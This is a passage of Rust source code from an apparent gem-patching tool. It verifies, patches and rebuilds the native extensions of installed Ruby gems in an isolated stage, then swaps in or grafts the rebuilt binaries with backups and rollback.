    let record: HashMap<&str, &PatchFileInfo> = files
        .iter()
        .map(|(key, info)| (normalize_file_path(key), info))
        .collect();
    let mut agreed = 0;
    for rel in tree_files(staged) {
        let theirs = installed.join(&rel);
        // Only a file that is not there is one the copy does not hold. One
        // that cannot be probed is not compared, so it proves nothing.
        match try_entry_type(&theirs) {
            Ok(None) => continue,
            Ok(Some(kind)) if !kind.is_file() => {
                return Err(format!("{rel} is not a file in the installed gem"))
            }
            Ok(Some(_)) => {}
            Err(e) => return Err(format!("{rel}: in the installed gem, {e}")),
        }
        let (Ok(ours), Ok(theirs)) = (
            compute_file_git_sha256_sync(&staged.join(&rel)),
            compute_file_git_sha256_sync(&theirs),
        ) else {
            return Err(format!("{rel} could not be read to compare"));
        };
        match record.get(rel.as_str()) {
            _ if ours == theirs => agreed += 1,
            Some(info) if info.after_hash == theirs => agreed += 1,
            // The installed file is the one the record replaces, and the
            // archive's is another: not the gem the copy was installed
            // from. Content that is neither is the mismatch policy's.
            Some(info) if info.before_hash != theirs => {}
            _ => return Err(format!("{rel} differs from the installed gem's")),
        }
    }
    if agreed == 0 {
        return Err("it shares no file with the installed gem".to_string());
    }
    Ok(agreed)
}

/// Lay the record's files over the staged source gem, with the engine that
/// patches an installed copy. Every `beforeHash` is checked against the
/// pristine gem (`Strict`, whatever the run's policy for the installed
/// copy): a mismatch means the archive is not the gem the patch was written
/// for. A file the record changes and the source gem does not pack is left
/// out when it is no build input (a platform gem's own file). `Err` is the
/// engine's reason.
async fn patch_staged_gem(
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &str,
    staged: &StagedGem,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
    sources: &PatchSources<'_>,
) -> Result<(), String> {
    let mut staged_files = files.clone();
    for (key, info) in files {
        if info.before_hash.is_empty() || scope.inputs.contains(key) {
            continue;
        }
        let path = normalize_file_path(key);
        let missing = is_safe_relative_subpath(path)
            && matches!(
                tokio::fs::symlink_metadata(staged.gem_dir.join(path)).await,
                Err(e) if e.kind() == std::io::ErrorKind::NotFound
            );
        if missing {
            staged_files.remove(key);
        }
    }
    let applied = apply_package_patch(
        read_scope,
        package_key,
        &staged.gem_dir,
        &staged_files,
        sources,
        false,
        MismatchPolicy::Strict,
    )
    .await;
    if applied.success {
        Ok(())
    } else {
        Err(applied
            .error
            .unwrap_or_else(|| "the patch did not apply".to_string()))
    }
}

/// The patched content the stage is built from: the caller's in-memory
/// blobs for the record, and the bytes of every record file the installed
/// copy already holds patched. A copy whose sources an earlier run patched
/// is rebuilt from them even when their blobs are no longer on disk.
async fn stage_blobs(
    pkg_path: &Path,
    files: &HashMap<String, PatchFileInfo>,
    sources: &PatchSources<'_>,
) -> HashMap<String, Vec<u8>> {
    let mut out = HashMap::new();
    for (key, info) in files {
        if let Some(bytes) = sources.mem_blobs.and_then(|m| m.get(&info.after_hash)) {
            out.insert(info.after_hash.clone(), bytes.clone());
            continue;
        }
        let path = normalize_file_path(key);
        if !is_safe_relative_subpath(path) {
            continue;
        }
        if let Ok(bytes) = crate::utils::fs::read_regular_to_bytes(&pkg_path.join(path)).await {
            if compute_git_sha256_from_bytes(&bytes) == info.after_hash {
                out.insert(info.after_hash.clone(), bytes);
            }
        }
    }
    out
}

/// Put the gems the staged gem's build depends on, and no gem on the
/// build's `GEM_PATH` provides, into the stage home: each is the newest
/// release its requirement allows, downloaded from the default registry
/// and verified against its index ([`GemSource::dependency`]), then
/// installed there by RubyGems. The user's gem home is never written.
/// `Err` names what is missing.
async fn stage_dependencies(
    copy: &GemCopy,
    probe: &Probe,
    staged: &StagedGem,
    stage: &Stage,
    gems: &GemSource,
    env: &RubyEnv,
) -> Result<(), String> {
    let versions = probe
        .facts
        .as_ref()
        .map(RubyFacts::versions)
        .unwrap_or_default();
    let mut staged_names: Vec<String> = Vec::new();
    loop {
        let run = RubyRun::MissingDeps {
            spec: &staged.spec_path,
            stage_home: &stage.home,
        };
        stage.beat();
        let stdout = run_ruby(&probe.ruby, run, copy, env, PROBE_TIMEOUT).await?;
        if !stdout
            .lines()
            .any(|line| line.trim_end() == "sp_deps_checked")
        {
            return Err(format!(
                "{}: unreadable dependency output",
                probe.ruby.display()
            ));
        }
        let missing: Vec<(String, String)> = tagged_lines(&stdout, "sp_missing")
            .into_iter()
            .filter_map(|fields| Some((fields.first()?.to_string(), fields.get(1)?.to_string())))
            .collect();
        if missing.is_empty() {
            return Ok(());
        }
        for (name, requirement) in missing {
            let needed =
                format!("its build needs the gem {name} ({requirement}), which is not installed");
            if gems.offline() {
                return Err(format!("{needed}, and this run is offline"));
            }
            // Staged a moment ago and still missing: installing it again
            // would loop.
            if staged_names.contains(&name) || staged_names.len() >= MAX_STAGED_DEPENDENCIES {
                return Err(format!("{needed} and could not be staged for the build"));
            }
            stage.beat();
            let (id, bytes) = gems
                .dependency(&name, &requirement, &versions)
                .await
                .map_err(|why| format!("{needed} and could not be downloaded ({why})"))?;
            let archive = stage.root.join(format!("{}.gem", id.full_name()));
            {
                let archive = archive.clone();
                crate::utils::fs::run_blocking(move || std::fs::write(archive, bytes))
                    .await
                    .map_err(|e| format!("{needed} and could not be staged ({e})"))?;
            }
            let run = RubyRun::Install {
                archive: &archive,
                stage_home: &stage.home,
            };
            stage.beat();
            // A gem the build needs may have an extension of its own.
            env.say(&format!(
                "Installing {} into the build stage: the build of {} needs it.",
                id.full_name(),
                copy.full_name
            ));
            let stdout = run_ruby(&probe.ruby, run, copy, env, BUILD_TIMEOUT)
                .await
                .map_err(|why| format!("{needed} and did not install into the stage:\n{why}"))?;
            if parse_installed(&stdout).is_none_or(|(full_name, _)| full_name != id.full_name()) {
                return Err(format!("{needed} and did not install into the stage"));
            }
            staged_names.push(name);
        }
    }
}

/// Whether a gem path is under one of `require_paths` (a gem that requires
/// from its root says nothing about a file).
fn under_require_path(path: &str, require_paths: &[String]) -> bool {
    require_paths.iter().any(|require_path| {
        let dir = require_path.trim_start_matches("./").trim_end_matches('/');
        !dir.is_empty()
            && dir != "."
            && path
                .strip_prefix(dir)
                .is_some_and(|rest| rest.starts_with('/'))
    })
}

/// Whether a file name is a shared library's (`x.so`, `x.bundle`,
/// `libx.dylib`, `x.dll`, `libx.so.1`, or the suffix `dlext` of the
/// building Ruby): what Ruby, or FFI, loads compiled code from.
fn is_library_name(leaf: &str, dlext: Option<&str>) -> bool {
    let lower = leaf.to_ascii_lowercase();
    lower.contains(".so.")
        || lower.rsplit_once('.').is_some_and(|(stem, ext)| {
            !stem.is_empty()
                && (["so", "bundle", "dylib", "dll"].contains(&ext) || dlext == Some(ext))
        })
}

/// Whether Ruby could load the gem file `rel`: it is under a require path,
/// or a shared library by name wherever it sits.
fn is_loadable(rel: &str, require_paths: &[String], dlext: Option<&str>) -> bool {
    under_require_path(rel, require_paths) || is_library_name(leaf_of(rel), dlext)
}

/// The files of the gem tree at `gem_dir` that Ruby could load
/// ([`is_loadable`]), each with its git-sha256.
fn loadable_files(
    gem_dir: &Path,
    require_paths: &[String],
    dlext: Option<&str>,
) -> BTreeMap<String, String> {
    tree_files(gem_dir)
        .into_iter()
        .filter(|rel| is_loadable(rel, require_paths, dlext))
        .filter_map(|rel| {
            let hash = compute_file_git_sha256_sync(&gem_dir.join(&rel)).ok()?;
            Some((rel, hash))
        })
        .collect()
}

/// What a staged build left in the staged gem's own tree that Ruby could
/// load, beyond what it left in the extension dir: every loadable file
/// ([`loadable_files`]) the build created or changed (`before` is the tree
/// as it was built from), other than the `lib/` copies RubyGems makes of
/// the extension dir's artifacts and files that are byte for byte one of
/// those artifacts (a build dir `make clean` did not empty).
///
/// A gem whose build leaves a library there loads it from there (an FFI
/// gem's `ext/<name>/lib<name>.so`, a Rakefile build's `lib/<name>.so`).
/// Moving the extension dir in would leave the installed copy loading the
/// old one, and such a library can carry the paths of the tree it was
/// built in: that gem is built where it is installed, or not at all.
fn in_tree_products(
    built: &StagedBuild,
    before: &BTreeMap<String, String>,
    probe: &Probe,
) -> Vec<String> {
    let dlext = probe.facts.as_ref().map(|facts| facts.dlext.as_str());
    let artifacts = artifact_rels(&built.extension_dir);
    let lib_copies: Vec<String> = artifacts
        .iter()
        .map(|rel| format!("{}/{rel}", probe.require_path))
        .collect();
    let artifact_hashes: Vec<String> = artifacts
        .iter()
        .filter_map(|rel| compute_file_git_sha256_sync(&built.extension_dir.join(rel)).ok())
        .collect();
    loadable_files(&built.gem.gem_dir, &probe.require_paths, dlext)
        .into_iter()
        .filter(|(rel, hash)| {
            before.get(rel) != Some(hash)
                && !lib_copies.contains(rel)
                && !artifact_hashes.contains(hash)
        })
        .map(|(rel, _)| rel)
        .collect()
}

/// A record to lay over a staged source gem.
struct StagedRecord<'a> {
    read_scope: crate::utils::repo_root::ReadScope,
    package_key: &'a str,
    /// The installed copy, whose already patched files can stand in for
    /// blobs ([`stage_blobs`]).
    pkg_path: &'a Path,
    scope: &'a NativeScope,
    files: &'a HashMap<String, PatchFileInfo>,
    sources: &'a PatchSources<'a>,
}

/// Build the extension of `copy` from `archive` (its source gem, `source`)
/// in a stage inside its gem home, with `record` laid over the sources
/// (`None`: the gem as it shipped). Nothing of the installed copy is
/// touched. The steps, each of which must hold before the next:
///
/// 1. RubyGems unpacks the archive, which must be that gem and declare
///    extensions ([`unpack_in_stage`]).
/// 2. The unpacked tree is proven to be the installed copy's own source
///    ([`prove_own_source`]).
/// 3. The record is applied to it, every `beforeHash` holding
///    ([`patch_staged_gem`]).
/// 4. The gems its build lacks are staged beside it
///    ([`stage_dependencies`]), and RubyGems builds its extensions.
/// 5. The build left nothing Ruby loads outside the extension dir
///    ([`in_tree_products`]).
///
/// `Ok` hands back the open stage with the build in it; the caller closes
/// it ([`close_stage`]) once the build is in place. On `Err` the stage is
/// gone.
async fn build_from_source_gem(
    copy: &GemCopy,
    probe: &Probe,
    source: &GemId,
    archive: Vec<u8>,
    gems: &GemSource,
    env: &RubyEnv,
    record: Option<&StagedRecord<'_>>,
) -> Result<(Stage, StagedBuild), StageFailure> {
    let stage = {
        let copy = copy.clone();
        crate::utils::fs::run_blocking(move || open_stage(&copy)).await?
    };
    let built = build_in_stage(copy, probe, source, archive, gems, env, record, &stage).await;
    match built {
        Ok(built) => Ok((stage, built)),
        Err(failure) => {
            close_stage(stage, copy).await;
            Err(failure)
        }
    }
}

/// [`build_from_source_gem`], inside its open stage.
#[allow(clippy::too_many_arguments)]
async fn build_in_stage(
    copy: &GemCopy,
    probe: &Probe,
    source: &GemId,
    archive: Vec<u8>,
    gems: &GemSource,
    env: &RubyEnv,
    record: Option<&StagedRecord<'_>>,
    stage: &Stage,
) -> Result<StagedBuild, StageFailure> {
    let staged = unpack_in_stage(copy, probe, source, archive, stage, env)
        .await
        .map_err(StageFailure::Unpack)?;
    {
        let (installed, unpacked) = (copy.gem_dir.clone(), staged.gem_dir.clone());
        let files = record.map(|r| r.files.clone()).unwrap_or_default();
        crate::utils::fs::run_blocking(move || prove_own_source(&installed, &unpacked, &files))
            .await
            .map_err(StageFailure::NotOwnSource)?;
    }
    // What the installed copy's build used up of the gem, while the stage
    // still holds it: only a copy RubyGems built is ever built in place.
    let used_up = if source.full_name() == copy.full_name {
        let (installed, unpacked) = (copy.gem_dir.clone(), staged.gem_dir.clone());
        crate::utils::fs::run_blocking(move || used_up_files(&installed, &unpacked)).await
    } else {
        Vec::new()
    };
    // The record over the pristine source gem, before anything runs.
    if let Some(record) = record {
        let blobs = stage_blobs(record.pkg_path, record.files, record.sources).await;
        let sources = PatchSources {
            blobs_path: record.sources.blobs_path,
            mem_blobs: Some(&blobs),
        };
        patch_staged_gem(
            record.read_scope,
            record.package_key,
            &staged,
            record.scope,
            record.files,
            &sources,
        )
        .await
        .map_err(StageFailure::Mismatch)?;
    }
    let dlext = probe.facts.as_ref().map(|facts| facts.dlext.clone());
    let before = {
        let (gem_dir, require_paths) = (staged.gem_dir.clone(), probe.require_paths.clone());
        crate::utils::fs::run_blocking(move || {
            loadable_files(&gem_dir, &require_paths, dlext.as_deref())
        })
        .await
    };
    stage_dependencies(copy, probe, &staged, stage, gems, env)
        .await
        .map_err(StageFailure::Dependencies)?;
    let run = RubyRun::StageBuild {
        spec: &staged.spec_path,
        stage_home: &stage.home,
        // The source gem of a copy RubyGems built is the copy's own gem; a
        // precompiled copy's is the ruby-platform gem of its version.
        recorded_args: source.full_name() == copy.full_name,
    };
    stage.beat();
    // Nothing reads the staged tree between here and the check below but
    // the build.
    let watch = match record {
        Some(record) => {
            let (gem_dir, scope) = (staged.gem_dir.clone(), record.scope.clone());
            Some(crate::utils::fs::run_blocking(move || watch_inputs(&gem_dir, &scope)).await)
        }
        None => None,
    };
    let from = match record {
        Some(_) => "its source gem with the patch applied",
        None => "its source gem",
    };
    let stdout = run_build(probe, run, copy, env, from)
        .await
        .map_err(StageFailure::Build)?;
    if let Some(watch) = watch {
        let (gem_dir, root) = (staged.gem_dir.clone(), stage.root.clone());
        let unread =
            crate::utils::fs::run_blocking(move || unread_inputs(&gem_dir, &watch, &root)).await;
        if unread.is_some() {
            return Err(StageFailure::NotRead);
        }
    }
    let reported = tagged_lines(&stdout, "sp_built")
        .into_iter()
        .find_map(|fields| fields.first().map(PathBuf::from))
        .ok_or_else(|| {
            StageFailure::Build(format!("{}: unreadable build output", probe.ruby.display()))
        })?;
    // The one dir RubyGems builds this gem into, inside the stage home.
    let label = ext_dir_label(&stage.home, &reported);
    let extension_dir = stage.home.join(&label);
    if !is_confined_ext_label(&source.full_name(), &label)
        || !extension_dir.join(BUILD_COMPLETE).is_file()
    {
        return Err(StageFailure::Build(format!(
            "the build exited cleanly but left no finished extension in the stage ({})",
            reported.display()
        )));
    }
    let built = StagedBuild {
        gem: staged,
        extension_dir,
        label,
    };
    let (products, created) = {
        let (built, probe) = (built.clone(), probe.clone());
        crate::utils::fs::run_blocking(move || {
            let products = in_tree_products(&built, &before, &probe);
            let created = products
                .iter()
                .filter(|rel| !before.contains_key(*rel))
                .cloned()
                .collect();
            (products, created)
        })
        .await
    };
    if !products.is_empty() {
        return Err(StageFailure::InTree {
            products,
            seen: SeenInStage { created, used_up },
        });
    }
    Ok(built)
}

/// Move the tree `from` to `to` (which is not there): a rename on one
/// filesystem, a copy across two.
fn move_tree(from: &Path, to: &Path) -> std::io::Result<()> {
    if let Some(parent) = to.parent() {
        std::fs::create_dir_all(parent)?;
    }
    match std::fs::rename(from, to) {
        Ok(()) => Ok(()),
        Err(_) => copy_tree_sync(from, to),
    }
}

/// A regular file, not a symlink to one.
fn is_real_file(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok_and(|m| m.is_file())
}

/// Replace `dst` with the bytes of the regular file `src` ([`replace_file`]),
/// with `mode`'s permissions, or `src`'s when there is none to keep.
fn replace_with_file(
    src: &Path,
    dst: &Path,
    mode: Option<std::fs::Permissions>,
) -> std::io::Result<()> {
    let bytes = read_regular_to_bytes_sync(src)?;
    let perms = match mode {
        Some(perms) => perms,
        None => std::fs::metadata(src)?.permissions(),
    };
    replace_file(dst, |stage| {
        std::fs::write(stage, &bytes)?;
        std::fs::set_permissions(stage, perms)
    })
}

/// Put a staged build in the place of the installed copy's: the staged
/// extension dir becomes the copy's, and the `lib/` copies RubyGems made of
/// its artifacts in the stage replace the installed ones. The original
/// build is backed up first (`back_up`: with the record's files the copy
/// did not hold), the current one is parked while the new one moves in, and
/// the marker records the result, exactly as an in-place [`rebuild`] leaves
/// them. On failure the previous build is put back.
fn install_staged_build(
    copy: &GemCopy,
    probe: &Probe,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
    staged: &StagedBuild,
    back_up: Option<&[String]>,
) -> Result<(), String> {
    // The stage was built by the Ruby that owns the copy, so both name the
    // same `extensions/<platform>/<abi>/<full_name>`.
    if staged.label != ext_dir_label(&copy.home, &probe.extension_dir) {
        return Err(format!(
            "the staged build is in {}, not the installed extension's {}",
            staged.label,
            probe.extension_dir.display()
        ));
    }
    let made_backup = match back_up {
        Some(absent) => back_up_original(copy, probe, absent)
            .map_err(|e| format!("could not back up the original extension build: {e}"))?,
        None => false,
    };
    let drop_new_backup = || {
        if made_backup {
            let _ = remove_dir_if_exists(&copy.gem_dir.join(BACKUP_DIR));
        }
    };
    let aside = match set_aside(copy, probe) {
        Ok(aside) => aside,
        Err(e) => {
            drop_new_backup();
            return Err(format!(
                "could not move the current extension build aside: {e}"
            ));
        }
    };
    let moved_in = (|| -> std::io::Result<()> {
        move_tree(&staged.extension_dir, &probe.extension_dir)?;
        for rel in artifact_rels(&probe.extension_dir) {
            let Some(lib) = lib_rel(probe, &rel) else {
                continue;
            };
            // RubyGems copies an artifact under the require dir unless
            // `Gem.install_extension_in_lib` is off: the staged gem shows
            // which it did.
            if is_real_file(&staged.gem.gem_dir.join(&lib)) {
                replace_with_file(
                    &probe.extension_dir.join(&rel),
                    &copy.gem_dir.join(&lib),
                    None,
                )?;
            }
        }
        commit_build(copy, probe, scope, files, &aside, &[])
    })();
    let Err(error) = moved_in else {
        return Ok(());
    };
    match put_back(copy, probe, aside) {
        Ok(()) => {
            drop_new_backup();
            Err(format!(
                "the rebuilt extension could not be moved into place: {error}"
            ))
        }
        Err(e) => Err(format!(
            "the rebuilt extension could not be moved into place: {error}\n(the previous build \
             could not be put back: {e}; run `gem pristine {} --extensions` to rebuild it)",
            gem_name_of(&copy.full_name)
        )),
    }
}

/// One prebuilt binary of a precompiled copy, and the staged artifact that
/// replaces it.
#[derive(Debug, Clone, PartialEq, Eq)]
struct Graft {
    staged: PathBuf,
    /// The prebuilt binary, relative to the gem dir
    /// (`lib/nokogiri/3.4/nokogiri.bundle`).
    target: String,
}

/// Every regular file named `leaf` under `dir`, a dir inside `base`, as
/// paths relative to `base` ([`tree_files`]).
fn files_named(dir: &Path, leaf: &str, base: &Path) -> Vec<String> {
    let Ok(prefix) = dir.strip_prefix(base) else {
        return Vec::new();
    };
    let prefix: Vec<String> = prefix
        .components()
        .map(|c| c.as_os_str().to_string_lossy().into_owned())
        .collect();
    tree_files(dir)
        .into_iter()
        .filter(|rel| leaf_of(rel) == leaf)
        .map(|rel| {
            let mut parts = prefix.clone();
            parts.push(rel);
            parts.join("/")
        })
        .collect()
}

/// Match every extension the staged build produced to the prebuilt binary
/// of `copy` that Ruby loads in its place.
///
/// A precompiled gem keeps one binary per Ruby minor in the rake-compiler
/// layout, `<require path>/<dir>/<major.minor>/<file>` (nokogiri's
/// `lib/nokogiri/3.4/nokogiri.bundle`, sqlite3's
/// `lib/sqlite3/3.3/sqlite3_native.so`), where a source build has
/// `<dir>/<file>`; the building Ruby's minor picks the one. A gem that
/// keeps a single binary elsewhere is matched by its file name when exactly
/// one file under the require path has it. `Err` when an extension has no
/// counterpart, or more than one: grafting on a guess would leave Ruby
/// loading the old code.
fn plan_graft(copy: &GemCopy, probe: &Probe, staged: &StagedBuild) -> Result<Vec<Graft>, String> {
    let facts = probe
        .facts
        .as_ref()
        .ok_or_else(|| format!("{} did not say which Ruby it is", probe.ruby.display()))?;
    let minor = facts.minor().ok_or_else(|| {
        format!(
            "{} reports the Ruby version {:?}",
            probe.ruby.display(),
            facts.ruby_version
        )
    })?;
    let built: Vec<String> = artifact_rels(&staged.extension_dir)
        .into_iter()
        .filter(|rel| {
            rel.rsplit_once('.')
                .is_some_and(|(_, ext)| ext == facts.dlext)
        })
        .collect();
    if built.is_empty() {
        return Err(format!(
            "the source gem's build left no .{} extension to replace a prebuilt one with",
            facts.dlext
        ));
    }
    let gem_root = canonical(&copy.gem_dir);
    let mut grafts: Vec<Graft> = Vec::new();
    for rel in built {
        let (dir, leaf) = match rel.rsplit_once('/') {
            Some((dir, leaf)) => (format!("{dir}/"), leaf),
            None => (String::new(), rel.as_str()),
        };
        let exact = format!("{}/{dir}{minor}/{leaf}", probe.require_path);
        let target = if is_real_file(&copy.gem_dir.join(&exact)) {
            exact
        } else {
            let mut named = files_named(&probe.lib_dir, leaf, &copy.gem_dir);
            match named.len() {
                1 => named.remove(0),
                0 => {
                    return Err(format!(
                        "the gem ships no prebuilt {leaf} for Ruby {minor} ({exact} is not there)"
                    ))
                }
                _ => {
                    return Err(format!(
                        "the gem ships no prebuilt {leaf} for Ruby {minor} ({exact} is not \
                         there), only {}",
                        named.join(", ")
                    ))
                }
            }
        };
        // Inside the gem dir, whatever links its tree holds.
        let confined = is_safe_relative_subpath(&target)
            && match (&gem_root, canonical(&copy.gem_dir.join(&target))) {
                (Some(root), Some(path)) => path.starts_with(root),
                _ => false,
            };
        if !confined || grafts.iter().any(|g| g.target == target) {
            return Err(format!(
                "the prebuilt binary {target} cannot be told apart from another file to replace"
            ));
        }
        grafts.push(Graft {
            staged: staged.extension_dir.join(&rel),
            target,
        });
    }
    Ok(grafts)
}

/// Back up the prebuilt binaries a graft is about to replace to
/// [`BACKUP_DIR`], with the record's files the copy never shipped
/// (`absent`). A binary the copy's marker lists is socket-patch's build:
/// its original is in the backup already, or gone. A backup that exists
/// takes in the binaries it does not hold yet (a graft under another Ruby
/// replaces another of the gem's binaries) and the `absent` files it does
/// not list. `Ok(true)` when this call made the backup.
fn back_up_prebuilt(copy: &GemCopy, grafts: &[Graft], absent: &[String]) -> std::io::Result<bool> {
    let backup = copy.gem_dir.join(BACKUP_DIR);
    let marker = read_marker_sync(&copy.gem_dir);
    let original = |target: &str| {
        !marker
            .as_ref()
            .is_some_and(|m| m.grafted && m.lib_artifacts.contains_key(target))
    };
    let save = |into: &Path, target: &str| -> std::io::Result<()> {
        let src = copy.gem_dir.join(target);
        let dst = into.join("lib").join(target);
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::write(&dst, read_regular_to_bytes_sync(&src)?)?;
        std::fs::set_permissions(&dst, std::fs::symlink_metadata(&src)?.permissions())
    };
    // As [`back_up_original`]: only "not there" makes a new backup.
    if let Some(kind) = try_entry_type(&backup)? {
        let known = kind
            .is_dir()
            .then(|| read_regular_to_bytes_sync(&backup.join(BACKUP_INFO)).ok())
            .flatten()
            .and_then(|bytes| serde_json::from_slice::<BackupInfo>(&bytes).ok());
        if let Some(mut info) = known.filter(|info| info.grafted) {
            let before = (info.lib_files.len(), info.absent_files.len());
            for graft in grafts {
                if original(&graft.target) && !info.lib_files.contains(&graft.target) {
                    save(&backup, &graft.target)?;
                    info.lib_files.push(graft.target.clone());
                }
            }
            for path in absent {
                if !info.absent_files.contains(path) {
                    info.absent_files.push(path.clone());
                }
            }
            if before != (info.lib_files.len(), info.absent_files.len()) {
                write_backup_info(&backup, &info)?;
            }
        }
        return Ok(false);
    }
    // A marker that cannot be read says nothing of which binaries are the
    // gem's own.
    if marker.is_none() && try_entry_type(&copy.gem_dir.join(MARKER_FILE))?.is_some() {
        return Ok(false);
    }
    let fresh: Vec<&Graft> = grafts.iter().filter(|g| original(&g.target)).collect();
    if fresh.is_empty() {
        return Ok(false);
    }
    let stage = copy.gem_dir.join(format!("{BACKUP_DIR}.tmp"));
    remove_dir_if_exists(&stage)?;
    std::fs::create_dir_all(&stage)?;
    for graft in &fresh {
        save(&stage, &graft.target)?;
    }
    let info = BackupInfo {
        lib_files: fresh.iter().map(|g| g.target.clone()).collect(),
        grafted: true,
        absent_files: absent.to_vec(),
        ..BackupInfo::default()
    };
    write_backup_info(&stage, &info)?;
    std::fs::rename(&stage, &backup)?;
    Ok(true)
}

/// Replace each prebuilt binary with the staged build's ([`replace_file`]:
/// a Ruby that has the old one mapped keeps its pages), then record the
/// marker that attests them. The marker keeps the binaries an earlier
/// graft of the same record replaced for another Ruby, while they are
/// still the built ones. A step that fails puts every binary back as it
/// was.
fn graft_binaries(
    copy: &GemCopy,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
    grafts: &[Graft],
) -> std::io::Result<()> {
    let mut previous: Vec<LibSnapshot> = Vec::new();
    for graft in grafts {
        let path = copy.gem_dir.join(&graft.target);
        let perms = std::fs::symlink_metadata(&path)?.permissions();
        previous.push((
            graft.target.clone(),
            read_regular_to_bytes_sync(&path)?,
            perms,
        ));
    }
    let earlier = read_marker_sync(&copy.gem_dir).filter(|m| {
        m.grafted && marker_sources_match(m, scope, files) && marker_artifacts_hold(m, copy, scope)
    });
    let grafted = (|| -> std::io::Result<()> {
        let mut marker = BuildMarker {
            schema: GRAFT_MARKER_SCHEMA,
            grafted: true,
            lib_artifacts: earlier.map(|m| m.lib_artifacts).unwrap_or_default(),
            ..BuildMarker::default()
        };
        for key in &scope.inputs {
            if let Some(info) = files.get(key) {
                marker.sources.insert(
                    normalize_file_path(key).to_string(),
                    info.after_hash.clone(),
                );
            }
        }
        for (graft, (_, _, perms)) in grafts.iter().zip(&previous) {
            let path = copy.gem_dir.join(&graft.target);
            replace_with_file(&graft.staged, &path, Some(perms.clone()))?;
            marker
                .lib_artifacts
                .insert(graft.target.clone(), compute_file_git_sha256_sync(&path)?);
        }
        write_marker(copy, &marker)
    })();
    if grafted.is_err() {
        for (target, bytes, perms) in &previous {
            let _ = replace_file(&copy.gem_dir.join(target), |stage| {
                std::fs::write(stage, bytes)?;
                std::fs::set_permissions(stage, perms.clone())
            });
        }
    }
    grafted
}

/// The record as the installed copy takes it. A build input the copy does
/// not hold is added to it, whatever content the record says it replaces:
/// the source gem packs files an installed copy lacks (a precompiled gem
/// never shipped nokogiri's `patches/**`; a build deletes its `ports/**`
/// once it is done). That content is checked where it exists, in the
/// source gem the extension is rebuilt from ([`patch_staged_gem`]), so the
/// result is only used for a rebuild from that gem. Returns the record so
/// adjusted and the (normalized) paths it adds.
async fn files_as_installed(
    copy: &GemCopy,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
) -> (HashMap<String, PatchFileInfo>, Vec<String>) {
    let mut out = files.clone();
    let mut absent = Vec::new();
    for key in &scope.inputs {
        let Some(info) = out.get_mut(key).filter(|i| !i.before_hash.is_empty()) else {
            continue;
        };
        let path = normalize_file_path(key);
        let missing = is_safe_relative_subpath(path)
            && matches!(
                tokio::fs::symlink_metadata(copy.gem_dir.join(path)).await,
                Err(e) if e.kind() == std::io::ErrorKind::NotFound
            );
        if missing {
            info.before_hash.clear();
            absent.push(path.to_string());
        }
    }
    (out, absent)
}

/// What the gemspec of the gem copy at `pkg_path` says of it
/// ([`SpecFacts`]): its platform when it is a platform gem's
/// (`arm64-darwin`, `x86_64-linux-gnu`, `java`; none for a
/// `ruby`-platform copy) and the release it names. `None` for a dir that
/// is no RubyGems install, or whose gemspec cannot be read.
async fn copy_facts(pkg_path: &Path) -> Option<SpecFacts> {
    let copy = GemCopy::of(pkg_path)?;
    let spec_text = crate::utils::fs::read_regular_to_string(&copy.spec_path)
        .await
        .ok()?;
    Some(SpecFacts::of(&spec_text, &copy.full_name))
}

/// Of the manifest records `keys` (the purls of one gem version), the
/// ones written for the build the gem copy at `pkg_path` is, by its own
/// gemspec: the records that are the copy's own. For a platform gem's
/// copy that is the record that names its platform (the first one, when
/// two spell it). For a `ruby`-platform copy it is every ruby-platform
/// record: `?platform=ruby`, and an unqualified purl a manifest may hold
/// beside it. Empty: the dir is no RubyGems install, its gemspec does not
/// say which release it is, or no record is for the copy's build.
///
/// Every reader that picks records for a copy asks this (`apply`,
/// `apply --check`, `vex`, `rollback`): when a record of the copy's own
/// matches it, no record of another build of the same version is applied
/// to the copy or judged on it. The builds of a version pack the same
/// Ruby sources, so a file alone matches a copy to the records of builds
/// that are not installed (#2545).
pub async fn own_platform_records<'k>(
    pkg_path: &Path,
    keys: impl IntoIterator<Item = &'k str>,
) -> Vec<&'k str> {
    let Some(facts) = copy_facts(pkg_path).await else {
        return Vec::new();
    };
    let mut keys = keys.into_iter();
    match facts.platform {
        Some(platform) => keys
            .find(|key| names_platform(key, &platform))
            .into_iter()
            .collect(),
        None if facts.release.is_some() => {
            keys.filter(|key| is_ruby_platform_record(key)).collect()
        }
        None => Vec::new(),
    }
}

/// Whether the gem copy at `pkg_path` is, by its own gemspec, of the
/// platform the manifest record `key` was written for: a platform gem's
/// copy for the record that names its platform, a `ruby`-platform copy
/// for the ruby-platform record.
///
/// This reads which distribution the copy is without one byte of the
/// files a patch replaces, so it still answers after an earlier patch
/// rewrote them. `false` when nothing says so: a dir that is no RubyGems
/// install, or a copy whose gemspec is unreadable or names another gem
/// than its dir. `false` as well for the ruby-platform record on a
/// platform gem's copy: that record is applied to such a copy when its
/// files match (no record names the platform), which is a statement
/// about the files, not one the gemspec makes.
pub async fn copy_is_of_record_platform(pkg_path: &Path, key: &str) -> bool {
    let Some(copy) = GemCopy::of(pkg_path) else {
        return false;
    };
    let Ok(spec_text) = crate::utils::fs::read_regular_to_string(&copy.spec_path).await else {
        return false;
    };
    let facts = SpecFacts::of(&spec_text, &copy.full_name);
    if facts.release.is_none() {
        return false;
    }
    match facts.platform {
        None => is_ruby_platform_record(key),
        Some(platform) => names_platform(key, &platform),
    }
}

/// What says the record `key` was written for another build of the gem
/// than the copy at hand ([`another_builds_record`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AnotherBuild<'f> {
    /// The first of the record's files, by name, that only the other
    /// build holds as the record expects. `None` for a record that lists
    /// files both builds hold alone: the gemspecs alone tell it apart.
    pub file: Option<&'f str>,
    /// `true`: the copy does not hold the file. `false`: it is compiled
    /// code the copy holds with other content, or there is no such file.
    pub absent: bool,
    /// The platform the record names (`arm64-darwin`).
    pub recorded: String,
    /// The platform the copy's gemspec names; `ruby` for the source gem.
    pub installed: String,
}

/// Why the record `key`, with `files`, is another build's than the gem
/// copy at `pkg_path`: the first of its files, by name, that says so.
/// `None` for a record that may be the copy's, which is then matched as
/// any record is.
///
/// A record that names a platform (not `ruby`) is another build's
/// whenever the copy's gemspec names another one
